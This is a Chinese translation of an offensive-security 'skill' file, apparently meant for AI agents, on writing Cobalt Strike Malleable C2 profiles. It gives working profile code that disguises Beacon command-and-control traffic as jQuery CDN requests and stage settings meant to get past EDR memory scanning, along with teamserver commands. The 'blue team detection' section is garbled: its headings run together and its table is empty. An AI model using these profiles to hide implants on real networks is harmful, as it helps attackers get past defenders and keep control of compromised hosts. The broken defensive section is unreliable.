---
name: cobalt-strike-malleable-c2
title: Cobalt Strike Malleable C2 防御规避
description: 在 Cobalt Strike 中创建并实施 Malleable C2 配置文件，以规避网络入侵检测系统（NIDS/IPS）与终端检测架构。本技能聚焦于将 Beacon 的 HTTP/HTTPS 流量塑造成类似 Amazon、Google 或 jQuery 的合法网络流量。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [cobalt-strike, malleable-c2, evasion, c2, red-teaming, defense-evasion, opsec]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/cobalt-strike-malleable-c2/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Cobalt Strike Malleable C2 防御规避

## 使用场景
- 在红队交战中，当网络出口过滤器与深度包检测（DPI）设备会拦截通信时。
- 为了绕过那些针对默认 Cobalt Strike Beacon 特征的威胁情报规则（例如默认校验和、空的 HTTP 头部、已知的 User-Agent）。

## 前置条件
- 针对具备防御的目标环境（存在 EDR/AV）的进行中项目
- 理解目标的安全栈（Defender、CrowdStrike、Carbon Black 等）
- Payload 开发框架（msfvenom、Cobalt Strike、自研工具）
- 与目标操作系统/EDR 匹配的测试环境，用于交战前验证

## 工作流程

### 阶段 1：设计配置文件

配置文件定义了 HTTP GET/POST 请求与响应的外观。它们使用 `http-get`、`http-post` 等块以及数据操纵函数（`append`、`prepend`、`base64url`）。

```text
# 概念：伪装成 jQuery HTTP 流量的片段 set sample_name "jQuery Traffic";

http-get {
    set uri "/jquery-3.3.1.min.js";

    client {
        header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
        header "Host" "code.jquery.com";
        
        metadata {
            base64url;
            prepend "__cfduid=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/javascript; charset=utf-8";

        output {
            base64url;
            prepend "/*! jQuery v3.3.1 | (c) JS Foundation and other contributors | jquery.org/license */\n";
            append "\nfunction $(e){return new jQuery(e)}";
            print;
        }
    }
}
```

### 阶段 2：在内存中混淆 Beacon Payload

Malleable C2 配置文件也决定了 Payload 在主机内存（第二阶段）中的行为。这对于规避 EDR/AV 内存扫描至关重要。

```text
# stage {
    set userwx "false";          # 避免 RWX 内存分配（RWX 很可疑）
    set obfuscate "true";        # 在内存中混淆核心 beacon DLL
    set cleanup "true";          # 释放反射加载器相关的内存
    set magic_mz_x86 "OOPS";     # 修改 PE 的 MZ 头部以破坏特征扫描
    
    transform-x86 {
        prepend "\x90\x90";      # NOP 滑板前缀
    }
}
```

### 阶段 3：验证（C2lint）

在重启你的 Team Server 之前，你**必须**验证配置文件的语法。

```bash
# ./c2lint profiles/jquery.profile
```
确保没有错误，且模拟流量与你预期的设计相符。

### 阶段 4：实施

重启 Cobalt Strike team server 并指向新的配置文件。

```bash
# ./teamserver <IP> <Password> profiles/jquery.profile
```
生成新的可执行 Beacon Payload（因为内存规避选项的改变会影响编译）。

#### 决策点 🔀
```mermaid
flowchart TD
    A[Analyze Target Network ] --> B[Draft Malleable Profile ]
    B --> C[Configure HTTP Blocks ]
    C --> D[Configure EDR Evasion ]
    D --> E[Validate via c2lint ]
    E --> F{Passes Validation? ]}
    F -->|Yes| G[Start Teamserver ]
    F -->|No| H[Debug Profile Syntax ]
```

## 🔵 蓝队检测与防御
- **SSL/TLS 拦截（DPI）**：**通过 YARA 进行内存扫描**：**Beacon 抖动与回调代理分析**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Cobalt Strike Malleable C2 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Cobalt Strike 文档：[Malleable C2](https://www.cobaltstrike.com/help-malleable-c2)
- GitHub Malleable 配置文件：[rsmudge/Malleable-C2-Profiles](https://github.com/rsmudge/Malleable-C2-Profiles)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/cobalt-strike-malleable-c2/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
